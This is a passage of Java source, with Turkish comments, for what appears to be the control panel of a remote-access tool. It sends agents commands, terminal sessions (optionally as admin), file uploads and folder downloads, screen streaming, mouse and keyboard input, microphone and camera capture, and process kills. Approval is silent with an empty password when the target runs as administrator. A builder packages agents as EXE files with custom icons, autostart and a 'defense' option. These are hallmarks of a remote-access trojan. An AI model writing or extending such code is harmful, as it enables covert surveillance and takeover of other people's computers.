     *  agent listesini ve piyasa verilerini sessizce tazeleyerek arayüzü güncel tutar. */
    private void startAutoRefresher() {
        Thread r = new Thread(() -> {
            while (true) {
                try {
                    Thread.sleep(3500);
                } catch (InterruptedException e) {
                    return;
                }
                if (connected && wsRef.get() != null) {
                    try {
                        refreshAgents();
                        requestMarketStats();
                        long now = System.currentTimeMillis();
                        if (lastUptimeRewardMs == 0) lastUptimeRewardMs = now;
                        if (now - lastUptimeRewardMs >= 300000) { // 5 dakika
                            lastUptimeRewardMs = now;
                            rewardPfe(5, "5 Dakika Kesintisiz Aktif Ağ Katkısı (Proof-of-Uptime)");
                            ui.append("+5 PfE: 5 dakika kesintisiz ağ katkısı ödülü cüzdana işlendi.");
                        }
                    } catch (Exception ignored) {
                    }
                } else {
                    lastUptimeRewardMs = 0;
                }
            }
        }, "panel-autorefresh");
        r.setDaemon(true);
        r.start();
    }
    // ---------- komut/dosya gönderimi (hedef: seçili agent) ----------

    public void requestApproval() {
        if (!connected) {
            ui.append("Önce sunucuya bağlan.");
            return;
        }
        if (!hasTargetAgent()) {
            ui.append("Hedef makine seçilmedi — önce Makineler listesinden bir agent seçin.");
            return;
        }
        // Manuel istek sonrası kayıtlı şifre doğrulanınca, gelecek bağlantılarda oto-onay tekrar çalışsın.
        autoReapproveTried = false;
        if (rearming) {
            ui.append("Yükseltilmiş hedef aranıyor — otomatik bağlantı bekleniyor. Birkaç saniye sonra tekrar deneyin.");
            return;
        }
        // Önce hedefin durumunu öğren (yönetici mi?): cevaba göre istemsiz/
        // istemli akış seçilir. Hedef yönetici ise panel HİÇBİR ŞEY sormaz.
        pendingSessionPass = "";
        e2ePass = null;
        targetAdmin = false;
        e2ePNonce = E2E.nonce();
        e2eANonce = "";
        wsRef.get().sendText(Msg.object("type", "e_hello", "ver", 1,
                "from", "panel", "to", toAgent(), "pnonce", e2ePNonce), true);
        ui.append("E2E görüşmesi başlatıldı (hedef yönetici durumu öğreniliyor)...");
        helloSentAt = System.currentTimeMillis();
        startHelloTimeout();
    }

    /** Panel kapanıp açılınca kayıtlı erişim şifresi varsa ve hedef makine
     *  listede ise onayı sessizce yeniden kurar — kullanıcı şifreyi tekrar
     *  yazmak zorunda kalmaz. Bağlantı başına yalnızca bir kez denenir. */
    private void maybeAutoReapprove() {
        if (!connected || control || rearming || autoReapproveTried) return;
        if (!hasTargetAgent()) return;
        if (accessPass == null || accessPass.isEmpty()) return;
        autoReapproveTried = true;
        pendingSessionPass = "";
        e2ePass = accessPass;
        targetAdmin = false;
        e2ePNonce = E2E.nonce();
        e2eANonce = "";
        try {
            wsRef.get().sendText(Msg.object("type", "e_hello", "ver", 1,
                    "from", "panel", "to", toAgent(), "pnonce", e2ePNonce), true);
            ui.append("Kayıtlı şifreyle otomatik onay isteniyor...");
        } catch (Exception e) {
            ui.append("Otomatik onay gönderilemedi: " + e.getMessage());
        }
        helloSentAt = System.currentTimeMillis();
        startHelloTimeout();
    }

    /** e_hello yanıtı 15 sn'de gelmezse kullanıcıyı uyarır (hedef çevrimdışı/boş cevap). */
    private void startHelloTimeout() {
        synchronized (helloLock) {
            if (helloWaitRunning) return;
            helloWaitRunning = true;
        }
        new Thread(() -> {
            try {
                Thread.sleep(15000);
            } catch (InterruptedException ignored) {
            } finally {
                synchronized (helloLock) {
                    helloWaitRunning = false;
                }
            }
            if (helloSentAt != 0 && System.currentTimeMillis() - helloSentAt >= 15000) {
                helloSentAt = 0;
                ui.append("Hedef yanıt vermedi — agent çevrimiçi mi? Makineler listesini"
                        + " kontrol edin; listedeyse 'Onay İste' ile tekrar deneyin.");
            }
        }, "hello-timeout").start();
    }

    private void startE2eAuth(String pass) {
        e2ePass = pass == null ? "" : pass;
        String anonce = e2eANonce;
        if (anonce.isEmpty()) return;
        byte[] key = E2E.deriveKey(e2ePass, e2ePNonce, anonce);
        String proof = E2E.proof(key, "panel", e2ePNonce, anonce);
        sendAgentPlain(Msg.object("type", "e_auth", "ver", 1,
                "from", "panel", "to", toAgent(),
                "pnonce", e2ePNonce, "proof", proof));
        ui.append("E2E kanıtı gönderildi, onay bekleniyor...");
    }

    private void handleE2eHelloR(Map<String, String> m) {
        helloSentAt = 0;
        String anonce = Msg.get(m, "anonce", "");
        if (anonce.isEmpty()) return;
        targetAdmin = "true".equals(Msg.get(m, "admin", "false"));
        e2eANonce = anonce;
        if (targetAdmin) {
            // Yönetici hedef: şifre istem YOK — boş şifre yoluyla sessiz onay.
            ui.append("Hedef yönetici (yükseltilmiş) — onay istemsiz açılıyor.");
            pendingSessionPass = "";
            startE2eAuth("");
            return;
        }
        if (rearming) {
            // Yükseltme devranişi: yeni (yükseltilmiş) kopya henüz kaydolmamış olabilir.
            return;
        }
        if (e2ePass != null) {
            startE2eAuth(e2ePass);
            return;
        }
        // Hedef yönetici değil: erişim şifresi + opsiyonel oturum şifresi iste.
        String[] pw = promptApprovalSafe(accessPass);
        if (pw == null) {
            ui.append("Onay iptal edildi.");
            pendingSessionPass = "";
            return;
        }
        String pass = pw[0];
        String sessionPass = pw[1];
        if (pass.isEmpty()) {
            ui.append("Şifre boş — onay isteği gönderilmedi.");
            pendingSessionPass = "";
            return;
        }
        pendingSessionPass = sessionPass;
        startE2eAuth(pass);
    }

    /** promptApproval'ı EDT üzerinde çalıştırır (WS dinleme iş parçacığından güvenli). */
    private String[] promptApprovalSafe(final String prefill) {
        final String[][] out = new String[2][];
        final boolean[] done = new boolean[1];
        try {
            SwingUtilities.invokeAndWait(() -> {
                out[0] = ui.promptApproval(prefill);
                done[0] = true;
            });
        } catch (Exception e) {
            ui.append("Onay penceresi açılamadı: " + e.getMessage());
            return null;
        }
        if (!done[0]) return null;
        return out[0];
    }

    /** Panel->agent uygulama mesajı: E2E aktifse şifrelenip "e_app" sarmalına dönüşür. */
    private void sendAgent(String innerText) {
        if (e2eActive && e2eKey != null) {
            wsRef.get().sendText(Msg.object("type", "e_app", "ver", 1,
                    "from", "panel", "to", toAgent(),
                    "seq", e2eSeq++, "data", E2E.encrypt(e2eKey, innerText)), true);
        } else {
            sendAgentPlain(innerText);
        }
    }

    private void sendAgentPlain(String text) {
        wsRef.get().sendText(text, true);
    }

    private void onE2eAuthOk(Map<String, String> m) {
        boolean approved = "true".equals(Msg.get(m, "approved", ""));
        if (approved && e2eKey == null && e2ePass != null) {
            byte[] key = E2E.deriveKey(e2ePass, e2ePNonce, e2eANonce);
            String got = Msg.get(m, "proof", "");
            String expect = E2E.proof(key, "agent", e2ePNonce, e2eANonce);
            if (constantEquals(expect, got)) {
                e2eKey = key;
                e2eActive = true;
                control = true;
                rearming = false;
                elevReplacePending = false;
                boolean wasElevated = targetAdmin;
                targetAdmin = false;
                ui.append(wasElevated
                        ? "Yükseltilmiş ajana erişim yeniden kuruldu — kontrol AÇIK (uçtan uca şifreli)."
                        : "E2E doğrulandı — tam kontrol AÇIK (bağlantı uçtan uca şifreli).");
                if (wasElevated) return;
                if (!e2ePass.isEmpty()) setAccessPass(e2ePass);
                if (pendingSessionPass != null && !pendingSessionPass.isEmpty()) {
                    String sp = pendingSessionPass;
                    pendingSessionPass = "";
                    sendAgent(Msg.object("type", "admin_elevate", "ver", 1,
                            "from", "panel", "to", toAgent(), "pass", sp));
                    ui.append("Yönetici yükseltme deneniyor (oturum şifresi ile)...");
                }
                return;
            }
        }
        control = false;
        // Kayıtlı şifre reddedildiyse otomatik denemeyi durdur, kullanıcıya net mesaj ver.
        autoReapproveTried = true;
        ui.append("E2E onayı başarısız — kontrol kapalı. 'Onay İste' ile şifreyi yeniden girin.");
    }

    private boolean constantEquals(String a, String b) {
        if (a == null || b == null || a.length() != b.length()) return false;
        int r = 0;
        for (int i = 0; i < a.length(); i++) r |= a.charAt(i) ^ b.charAt(i);
        return r == 0;
    }

    /** Yükseltme başarılı olunca eski bağlantı ölür; yeni (yönetici) kopya ile
     *  E2E görüşmesini otomatik yeniden kurar — panel kapatılıp açılmadan devam eder.
     *
     *  İdswap testiyle kanıtlandı: yeni kopya kaydolsa bile e_hello bir süre ESKİ
     *  kopyaya gidebilir (sunucu session'ı yenilemeden önceki yarış). Bu yüzden
     *  admin=true gelene kadar her turda "sıfır" bir görüşme denenir; eski kopya
     *  yanıt verirse (admin=false) sessizce yeni pnonce ile denemeye devam edilir. */
    private void reArmAfterElevation() {
        elevReplacePending = true;
        lastListHadTarget = false;
        new Thread(() -> {
            rearming = true;
            control = false;
            ui.append("Yükseltilmiş hedef aranıyor (kontrol geçici kapalı)...");
            try {
                Thread.sleep(1000);
                for (int i = 0; i < 40 && !e2eActive; i++) {
                    if (!connected) return;
                    rearming = true;
                    targetAdmin = true;
                    pendingSessionPass = "";
                    e2ePass = "";
                    e2eKey = null;
                    e2eActive = false;
                    e2ePNonce = E2E.nonce();
                    e2eANonce = "";
                    if (i == 0 || i % 3 == 2) {
                        ui.append("Sıfır bağlantı deneniyor (" + (i + 1) + "/40)...");
                    }
                    wsRef.get().sendText(Msg.object("type", "e_hello", "ver", 1,
                            "from", "panel", "to", toAgent(), "pnonce", e2ePNonce), true);
                    for (int w = 0; w < 6 && !e2eActive; w++) Thread.sleep(150);
                }
            } catch (InterruptedException ignored) {
            } finally {
                rearming = false;
                elevReplacePending = false;
            }
            if (!e2eActive) {
                ui.append("Yükseltilmiş ajana otomatik erişim kurulamadı — 'Kontrol' ile yeniden onaylayın.");
            }
        }, "pfhae-rearm").start();
    }

    public void sendCmd(String cmd) {
        if (!gate()) return;
        if (cmd == null || cmd.isBlank()) return;
        sendAgent(Msg.object(
                "type", "cmd", "ver", 1,
                "from", "panel", "to", toAgent(), "cmd", cmd));
        ui.append("komut> " + cmd);
    }

    public long sendFile(File file, String dest) {
        if (!gate()) return -1;
        try {
            byte[] data = Files.readAllBytes(file.toPath());
            if (data.length > 20 * 1024 * 1024) {
                ui.append("Dosya 20MB sınırının üstünde.");
                return -1;
            }
            sendAgent(Msg.object(
                    "type", "file_put", "ver", 1,
                    "from", "panel", "to", toAgent(),
                    "name", file.getName(),
                    "dest", dest == null ? "" : dest,
                    "data", Base64.getEncoder().encodeToString(data)));
            ui.append("Dosya gönderiliyor: " + file.getName() + " -> " + (dest != null ? dest : "sandbox")
                    + " (" + data.length + " bayt)");
            return data.length;
        } catch (Exception e) {
            ui.append("Dosya okunamadı: " + e.getMessage());
            return -1;
        }
    }

    public void requestFile(String name) {
        requestFileTo(name, null);
    }

    /** Dosya iste; alınınca son şu hedeflere yazılır. localDest null ise downloads klasörü. */
    public void requestFileTo(String name, Path localDest) {
        if (!gate()) return;
        pendingDownload = (localDest == null) ? null : localDest.toAbsolutePath();
        sendAgent(Msg.object(
                "type", "file_get", "ver", 1,
                "from", "panel", "to", toAgent(), "name", name));
        ui.append("Dosya isteniyor: " + name
                + (pendingDownload == null ? " (downloads)" : " -> " + pendingDownload));
    }

    // ---------- uzak dosya çekme (tam yol; klasör zip — parçalı) ----------

    /** Fs gezgininden tam yol çek: dosya veya klasör (zip). */
    public void requestFsPull(String full, Path dest, boolean isDir) {
        if (!gate()) return;
        pendingPull = new PullState(full,
                dest == null ? null : dest.toAbsolutePath());
        sendAgent(Msg.object("type", "file_pull", "ver", 1,
                "from", "panel", "to", toAgent(), "name", full));
        ui.append("Çekiliyor: " + full + (isDir ? " (klasör -> zip)" : ""));
    }

    private static final class PullState {
        final String name;
        Path dest;
        int total;
        int count;
        int received;
        byte[] buf;

        PullState(String name, Path dest) {
            this.name = name;
            this.dest = dest;
        }
    }

    private void onPullAck(Map<String, String> m) {
        if (!"true".equals(Msg.get(m, "ok", "false"))) {
            pendingPull = null;
            ui.append("Çekme başarısız: " + Msg.get(m, "error", "?"));
            return;
        }
        if (pendingPull == null) return;
        int total = parseInt(Msg.get(m, "total", "0"), 0);
        if (total < 0 || total > 80 * 1024 * 1024) {
            pendingPull = null;
            ui.append("Çekme boyutu geçersiz — iptal.");
            return;
        }
        PullState ps = pendingPull;
        ps.total = total;
        ps.buf = new byte[total];
        ps.received = 0;
        ps.count = 0;
        Path target = ps.dest;
        if (target == null) {
            String leaf = Msg.get(m, "leaf", new File(ps.name).getName());
            target = downloads.resolve(leaf);
            ps.dest = target;
        }
    }

    private void onPullChunk(Map<String, String> m) {
        if (pendingPull == null || pendingPull.buf == null) return;
        PullState ps = pendingPull;
        int idx = parseInt(Msg.get(m, "idx", "-1"), -1);
        int count = parseInt(Msg.get(m, "count", "0"), 0);
        if (idx < 0 || count <= 0) return;
        byte[] data;
        try {
            data = Base64.getDecoder().decode(Msg.get(m, "data", ""));
        } catch (Exception e) {
            pendingPull = null;
            ui.append("Çekme bozuldu (veri çözülemedi): " + e.getMessage());
            return;
        }
        long chunk = (long) Math.ceil((double) ps.total / count);
        int off = (int) (idx * chunk);
        if (off + data.length > ps.buf.length) return;
        System.arraycopy(data, 0, ps.buf, off, data.length);
        ps.received++;
        ps.count = Math.max(ps.count, count);
        if (ps.received >= ps.count) {
            Path target = ps.dest != null ? ps.dest : downloads.resolve("pulled.bin");
            try {
                Files.write(target, ps.buf);
                ui.append("Alınan nesne kaydedildi: " + target.toAbsolutePath()
                        + " (" + ps.buf.length + " bayt)");
            } catch (Exception e) {
                ui.append("Kaydedilemedi: " + target.toAbsolutePath() + " — " + e.getMessage());
            }
            pendingPull = null;
        }
    }

    // ---------- Faz 3: fare / klavye / ekran ----------

    public void getScreen() {
        if (!gate()) return;
        ui.append("Ekran isteniyor...");
        sendAgent(Msg.object("type", "screen_get", "ver", 1,
                "from", "panel", "to", toAgent()));
    }

    public void mouseMove(int x, int y) {
        if (!gate()) return;
        sendAgent(Msg.object("type", "mouse_move", "ver", 1,
                "from", "panel", "to", toAgent(), "x", x, "y", y));
    }

    public void mouseClick(String button, boolean dbl) {
        if (!gate()) return;
        sendAgent(Msg.object("type", "mouse_click", "ver", 1,
                "from", "panel", "to", toAgent(), "button", button, "double", dbl));
        ui.append("fare tıklama: " + button + (dbl ? " (çift)" : ""));
    }

    /** Canlı modda sürükleme için: buton basılı tutma (release gelene dek). */
    public void mousePress(String button) {
        if (!gate()) return;
        sendAgent(Msg.object("type", "mouse_press", "ver", 1,
                "from", "panel", "to", toAgent(), "button", button));
    }

    public void mouseRelease(String button) {
        if (!gate()) return;
        sendAgent(Msg.object("type", "mouse_release", "ver", 1,
                "from", "panel", "to", toAgent(), "button", button));
    }

    public void mouseWheel(int amount) {
        if (!gate()) return;
        sendAgent(Msg.object("type", "mouse_wheel", "ver", 1,
                "from", "panel", "to", toAgent(), "amount", amount));
    }

    public void keyType(String text) {
        if (!gate() || text == null || text.isEmpty()) return;
        sendAgent(Msg.object("type", "key_type", "ver", 1,
                "from", "panel", "to", toAgent(), "text", text));
        ui.append("yazma: " + text);
    }

    public void keyPress(String key) {
        if (!gate() || key == null || key.isEmpty()) return;
        sendAgent(Msg.object("type", "key_press", "ver", 1,
                "from", "panel", "to", toAgent(), "key", key));
    }

    // ---------- canlı yayın (ayrı pencere) ----------

    public void startLive() {
        if (!gate()) return;
        sendAgent(Msg.object("type", "live_start", "ver", 1,
                "from", "panel", "to", toAgent(),
                "fps", 24, "maxW", 1920, "quality", 0.6));
        ui.openLiveWindow(toAgent());
        ui.append("Canlı yayın başlatılıyor (24fps, 1080p)...");
    }

    public void stopLive() {
        if (!connected) return;
        sendAgent(Msg.object("type", "live_stop", "ver", 1,
                "from", "panel", "to", toAgent()));
        ui.closeLiveWindow();
        ui.append("Canlı yayın durduruldu.");
    }

    public void showLiveFrame(String base64, int sw, int sh, boolean blank, boolean headless) {
        ui.showLiveFrame(base64, sw, sh, blank, headless);
    }

    public void requestMonitors() {
        if (!gate()) return;
        sendAgent(Msg.object("type", "monitor_list", "ver", 1,
                "from", "panel", "to", toAgent()));
    }

    public void setMonitor(String monitor) {
        if (!gate() || monitor == null || monitor.isEmpty()) return;
        sendAgent(Msg.object("type", "monitor_set", "ver", 1,
                "from", "panel", "to", toAgent(), "monitor", monitor));
    }

    public void audioToggle(boolean on) {
        audioToggle(on, "mic");
    }

    public void audioToggle(boolean on, String source) {
        if (!gate()) return;
        sendAgent(Msg.object("type", on ? "audio_start" : "audio_stop", "ver", 1,
                "from", "panel", "to", toAgent(), "source", on ? source : "mic"));
    }

    public void adjustLive(int fps, int maxW, float quality) {
        if (!gate()) return;
        sendAgent(Msg.object("type", "live_adjust", "ver", 1,
                "from", "panel", "to", toAgent(),
                "fps", fps, "maxW", maxW, "quality", quality));
    }

    // ---------- piyano / MIDI ----------

    public void pianoWindow() {
        ui.openPianoWindow();
    }

    public void pianoNote(int note, int velocity, boolean on) {
        if (!gate()) return;
        sendAgent(Msg.object("type", "piano_note", "ver", 1,
                "from", "panel", "to", toAgent(), "note", note, "vel", velocity, "on", on));
    }

    public void playMidi(File file) {
        if (!gate()) return;
        try {
            byte[] data = Files.readAllBytes(file.toPath());
            sendAgent(Msg.object("type", "midi_play", "ver", 1,
                    "from", "panel", "to", toAgent(),
                    "name", file.getName(),
                    "data", Base64.getEncoder().encodeToString(data)));
            ui.append("MIDI gönderiliyor ve çalınıyor: " + file.getName());
        } catch (Exception e) {
            ui.append("MIDI okunamadı: " + e.getMessage());
        }
    }

    public void stopMidi() {
        if (!connected) return;
        sendAgent(Msg.object("type", "midi_stop", "ver", 1,
                "from", "panel", "to", toAgent()));
    }

    // ---------- uzaktan yönetim: fs / görev / aygıt / kamera ----------

    public void requestFsRoot() {
        if (!gate()) return;
        sendAgent(Msg.object("type", "fs_root", "ver", 1,
                "from", "panel", "to", toAgent()));
    }

    public void requestFsPlaces() {
        if (!gate()) return;
        sendAgent(Msg.object("type", "fs_places", "ver", 1,
                "from", "panel", "to", toAgent()));
    }

    public void requestFs(String path) {
        if (!gate()) return;
        sendAgent(Msg.object("type", "fs_list", "ver", 1,
                "from", "panel", "to", toAgent(), "path", path));
    }

    public void requestFsDelete(String path) {
        if (!gate()) return;
        sendAgent(Msg.object("type", "fs_delete", "ver", 1,
                "from", "panel", "to", toAgent(), "path", path));
    }

    public void requestFsMkdir(String path) {
        if (!gate()) return;
        sendAgent(Msg.object("type", "fs_mkdir", "ver", 1,
                "from", "panel", "to", toAgent(), "path", path));
    }

    public void requestTerminalOpen(String id, String shell, boolean admin) {
        if (!gate()) return;
        sendAgent(Msg.object("type", "terminal_open", "ver", 1,
                "from", "panel", "to", toAgent(), "id", id, "shell", shell,
                "admin", admin ? "true" : "false"));
    }

    public void requestTerminalInput(String id, String data) {
        if (!gate()) return;
        sendAgent(Msg.object("type", "terminal_input", "ver", 1,
                "from", "panel", "to", toAgent(), "id", id, "data", data));
    }

    public void requestTerminalClose(String id) {
        if (!gate()) return;
        sendAgent(Msg.object("type", "terminal_close", "ver", 1,
                "from", "panel", "to", toAgent(), "id", id));
    }

    public void requestAgentScan() {
        if (!gate()) return;
        sendAgent(Msg.object("type", "agent_scan", "ver", 1,
                "from", "panel", "to", toAgent()));
    }

    public void requestAgentKill(String pids) {
        if (!gate()) return;
        sendAgent(Msg.object("type", "agent_kill", "ver", 1,
                "from", "panel", "to", toAgent(), "pids", pids));
    }

    public void requestProcs() {
        if (!gate()) return;
        sendAgent(Msg.object("type", "proc_list", "ver", 1,
                "from", "panel", "to", toAgent()));
    }

    public void requestKill(String pid) {
        if (!gate()) return;
        sendAgent(Msg.object("type", "proc_kill", "ver", 1,
                "from", "panel", "to", toAgent(), "pid", pid));
        ui.append("Süreç sonlandırma istendi: PID " + pid);
    }

    public void requestDevices() {
        if (!gate()) return;
        sendAgent(Msg.object("type", "device_list", "ver", 1,
                "from", "panel", "to", toAgent()));
    }

    public void deviceAction(String instance, String action) {
        if (!gate()) return;
        sendAgent(Msg.object("type", "device_set", "ver", 1,
                "from", "panel", "to", toAgent(), "instance", instance, "action", action));
        ui.append("Aygıt eylemi istendi: " + instance + " → " + action);
    }

    public void requestCamList() {
        if (!gate()) return;
        sendAgent(Msg.object("type", "cam_list", "ver", 1,
                "from", "panel", "to", toAgent()));
    }

    public void cameraStart(String name) {
        if (!gate()) return;
        sendAgent(Msg.object("type", "cam_start", "ver", 1,
                "from", "panel", "to", toAgent(), "name", name));
    }

    public void requestCamPhoto(String name) {
        if (!gate()) return;
        sendAgent(Msg.object("type", "cam_photo", "ver", 1,
                "from", "panel", "to", toAgent(), "name", name));
        ui.append("Fotoğraf çekimi istendi: " + (name == null || name.isEmpty() ? "(varsayılan kamera)" : name));
    }

    public void openLive() {
        startLive();
    }

    public void cameraStop() {
        if (!connected) return;
        sendAgent(Msg.object("type", "cam_stop", "ver", 1,
                "from", "panel", "to", toAgent()));
    }

    public void cameraWindow() {
        ui.openCameraWindow();
    }

    private boolean gate() {
        if (!connected) {
            ui.append("Önce sunucuya bağlan.");
            return false;
        }
        if (!control) {
            ui.append("Kontrol yok — önce agent onaylamalı.");
            return false;
        }
        return true;
    }

    // ---------- agent üret (üretilen agent seçili WS'i kullanır) ----------

    /**
     * Proje kökünü bulur:
     * 1) Tek dosya panel (exe) modunda launcher, gömülü buildkit.zip'i
     *    %LOCALAPPDATA%\pfhae-single\<hash>\buildkit altına açar; bu klasörde
     *    agent + panel olduğundan doğrudan o döner.
     * 2) Jar modunda user.dir zaten köktür; exe modunda (panel\exe\pfhae-panel)
     *    köke ulaşmak için yukarı çıkmak gerekir. Bulunamazsa user.dir döner.
     */
    private File projectRoot() {
        File bkit = new File(System.getProperty("user.dir", "."), "buildkit").getAbsoluteFile();
        if (new File(bkit, "agent").isDirectory() && new File(bkit, "panel").isDirectory()) {
            return bkit;
        }
        File dir = new File(System.getProperty("user.dir", ".")).getAbsoluteFile();
        while (dir != null) {
            if (new File(dir, "agent").isDirectory() && new File(dir, "panel").isDirectory()) {
                return dir;
            }
            dir = dir.getParentFile();
        }
        return new File(System.getProperty("user.dir", ".")).getAbsoluteFile();
    }

    /** Editör için proje kökü (agent/panel/shared kaynakları). */
    public File getProjectRoot() {
        return projectRoot();
    }

    public void buildAgent() {        PanelUI.BuildOptions opt = ui.promptBuild("Agent Üret", accessPass,
                new File(new File(projectRoot(), "agent"), "icons"));
        if (opt == null) {
            ui.append("Agent üretimi iptal edildi.");
            return;
        }
        if (opt.pass.isEmpty()) {
            ui.append("Şifre girilmedi — agent üretilmedi.");
            return;
        }
        setAccessPass(opt.pass);
        ui.append("Agent derleniyor ve " + wsUrl + " + şifre ile yapılandırılıyor (çıktı: " + opt.kind.label + ")...");
        String cfg = (opt.startB64 == null || opt.startB64.isEmpty())
                ? Msg.object("ws", wsUrl, "pass", CryptoUtil.encode(opt.pass),
                        "start", opt.startCmd, "autostart", opt.autostart, "defense", opt.defense,
                        "acct", acctToken, "owner", acctUser)
                : Msg.object("ws", wsUrl, "pass", CryptoUtil.encode(opt.pass),
                        "startb64", opt.startB64, "autostart", opt.autostart, "defense", opt.defense,
                        "acct", acctToken, "owner", acctUser);
        writeAgentConfig(cfg);
        File agentDir = new File(projectRoot(), "agent");
        if (!new File(agentDir, "build.bat").exists()) {
            ui.append("Agent derleme HATA: build.bat bulunamadı (" + agentDir + ").");
            ui.append("Agent üretimi için panel kaynak klasörden (jar modu) çalışmalı.");
            return;
        }
        var opts = opt;
        // 1) build.bat: dist\agent.jar üretir.
        // 2) JAR: agent.json Java ZipIO ile gömülür (jar.exe yerine — crash olmaz).
        // 3) EXE/MC: embed_config.bat çalışır (eskisi gibi).
        Runnable afterBuild = () -> {
            if (opts.kind == PanelUI.OutputKind.JAR) {
                try {
                    Path jarPath = new File(projectRoot(), "agent").toPath()
                            .resolve("dist").resolve("agent.jar");
                    Path jsonPath = new File(projectRoot(), "agent").toPath()
                            .resolve("dist").resolve("agent.json");
                    if (Files.exists(jarPath) && Files.exists(jsonPath)) {
                        byte[] jsonBytes = Files.readAllBytes(jsonPath);
                        embedFileInJar(jarPath, "agent.json", jsonBytes);
                        ui.append("[build] agent.json jar'a gömüldü (Java ZipIO): " + jarPath
                                + " (" + jsonBytes.length + " bayt)");
                    }
                } catch (Exception e) {
                    ui.append("JAR gömme hatası: " + e.getMessage());
                    logToFile("[build] JAR gömme HATASI: " + e);
                }
                shipAgent(opts.pass, opts.kind, opts.modJar, opts.destDir, cfg,
                        opts.startCmd, opts.startB64, opts.startName);
            } else {
                runAgentScript(agentDir, "embed_config.bat", () -> {
                    if (opts.kind == PanelUI.OutputKind.EXE) {
                        runAgentScript(agentDir, "pack_exe.bat", () -> shipAgent(opts.pass, opts.kind,
                                opts.modJar, opts.destDir, cfg, opts.startCmd, opts.startB64, opts.startName),
                                opts.iconFile);
                    } else {
                        shipAgent(opts.pass, opts.kind, opts.modJar, opts.destDir, cfg,
                                opts.startCmd, opts.startB64, opts.startName);
                    }
                });
            }
        };
        runAgentScript(agentDir, "build.bat", afterBuild);
    }

    /** Panel Üret: build_release -> embed_config -> (EXE ise pack_panel) -> ship. */
    public void buildPanel() {
        PanelUI.PanelBuildOptions opt = ui.promptPanelBuild("Panel Üret", wsUrl, id,
                new File(new File(projectRoot(), "agent"), "icons"));
        if (opt == null) {
            ui.append("Panel üretimi iptal edildi.");
            return;
        }
        String effWs = (opt.ws == null || opt.ws.isBlank()) ? wsUrl : opt.ws.trim();
        String effId = (opt.id == null || opt.id.isBlank()) ? id : opt.id.trim();
        String cfg = Msg.object("ws", effWs, "id", effId);
        writePanelConfig(cfg);
        File panelDir = new File(projectRoot(), "panel");
        if (!new File(panelDir, "build_release.bat").exists()) {
            ui.append("Panel üretim HATA: build_release.bat bulunamadı (" + panelDir + ").");
            ui.append("Panel üretimi için panel kaynak klasörden (jar modu) çalışmalı.");
            return;
        }
        ui.append("Panel derleniyor ve " + opt.kind.label + " olarak üretiliyor...");
        Runnable ship = () -> shipPanel(opt.kind, opt.destDir, cfg);
        Runnable afterEmbed = () -> {
            if (opt.kind == PanelUI.OutputKind.JAR) {
                try {
                    Path jarPath = new File(projectRoot(), "panel").toPath()
                            .resolve("dist").resolve("panel-release.jar");
                    Path jsonPath = new File(projectRoot(), "panel").toPath()
                            .resolve("dist").resolve("panel.json");
                    if (Files.exists(jarPath) && Files.exists(jsonPath)) {
                        byte[] jsonBytes = Files.readAllBytes(jsonPath);
                        embedFileInJar(jarPath, "panel.json", jsonBytes);
                        ui.append("[build] panel.json jar'a gömüldü (Java ZipIO): " + jarPath);
                    }
                } catch (Exception e) {
                    ui.append("Panel JAR gömme hatası: " + e.getMessage());
                    logToFile("[build] Panel JAR gömme HATASI: " + e);
                }
                ship.run();
            } else {
                ship.run();
            }
        };
        runAgentScript(panelDir, "build_release.bat", () -> runAgentScript(panelDir, "embed_config.bat", () -> {
            if (opt.kind == PanelUI.OutputKind.EXE) {
                runAgentScript(panelDir, "pack_panel.bat", ship, opt.iconFile);
            } else {
                afterEmbed.run();
            }
        }));
    }

    private void writePanelConfig(String cfg) {
        File root = projectRoot();
        try {
            Path distCfg = new File(root, "panel").toPath().resolve("dist").resolve("panel.json");
            Files.createDirectories(distCfg.getParent());
            Files.writeString(distCfg, cfg, StandardCharsets.UTF_8);
            ui.append("panel.json yazıldı: " + distCfg.toAbsolutePath());
        } catch (Exception e) {
            ui.append("panel.json yazılamadı (dist): " + e.getMessage());
        }
    }

    /** Üretilen paneli manifest ile hedef dizine kopyalar (veya dist altında bırakır). */
    private void shipPanel(PanelUI.OutputKind kind, String destDir, String cfgJson) {
        File root = projectRoot();
        try {
            Path singleDir = new File(root, "panel").toPath().resolve("dist" + File.separator + "single");
            Path exe = singleDir.resolve("pfhae-panel.exe");
            Path jar = new File(root, "panel").toPath().resolve("dist" + File.separator + "panel-release.jar");
            Map<String, Object> manifest = new LinkedHashMap<>();
            manifest.put("app", "pfhae-panel");
            manifest.put("built", java.time.Instant.now().toString());
            manifest.put("ws", Msg.get(Msg.parse(cfgJson), "ws", wsUrl));
            String product = "pfhae-panel";
            String mt = renderManifest(product, manifest);
            if (kind == PanelUI.OutputKind.EXE) {
                if (!Files.exists(exe)) {
                    ui.append("[güvenlik] tek dosya panel exe bulunamadı: " + exe);
                    return;
                }
                byte[] b = Files.readAllBytes(exe);
                manifest.put("exe_size", b.length);
                manifest.put("sha256_exe", ShipGuard.sha256(b));
                mt = renderManifest(product, manifest);
                if (destDir != null && !destDir.isEmpty()) {
                    Files.createDirectories(Paths.get(destDir));
                    Files.copy(exe, Paths.get(destDir).resolve(product + ".exe"),
                            StandardCopyOption.REPLACE_EXISTING);
                    Files.writeString(Paths.get(destDir).resolve(product + ".manifest.txt"), mt,
                            StandardCharsets.UTF_8);
                    ui.append("[dağıtım] tek dosya panel → " + destDir + " (manifest ile)");
                } else {
                    ui.append("[dağıtım] hedef dizin verilmedi — tek dosya panel\\dist\\single altında.");
                }
            } else {
                if (!Files.exists(jar)) {
                    ui.append("[güvenlik] panel jar bulunamadı: " + jar);
                    return;
                }
                byte[] b = Files.readAllBytes(jar);
                manifest.put("size", b.length);
                manifest.put("sha256", ShipGuard.sha256(b));
                mt = renderManifest(product, manifest);
                if (destDir != null && !destDir.isEmpty()) {
                    Files.createDirectories(Paths.get(destDir));
                    Files.copy(jar, Paths.get(destDir).resolve("pfhae-panel.jar"),
                            StandardCopyOption.REPLACE_EXISTING);
                    Files.writeString(Paths.get(destDir).resolve(product + ".manifest.txt"), mt,
                            StandardCharsets.UTF_8);
                    ui.append("[dağıtım] panel jar → " + destDir);
                } else {
                    ui.append("[dağıtım] hedef dizin verilmedi — panel jar panel\\dist altında.");
                }
            }
        } catch (Exception e) {
            ui.append("Panel dağıtım hatası: " + e.getMessage());
        }
    }

    /** Agent klasöründe bir .bat'i cmd /c ile çalıştırır; başarılıysa after çalışır. */
    private void runAgentScript(File agentDir, String bat, Runnable after, String... extraArgs) {
        try {
            ProcessBuilder pb = new ProcessBuilder("cmd", "/c", bat);
            for (String a : extraArgs) {
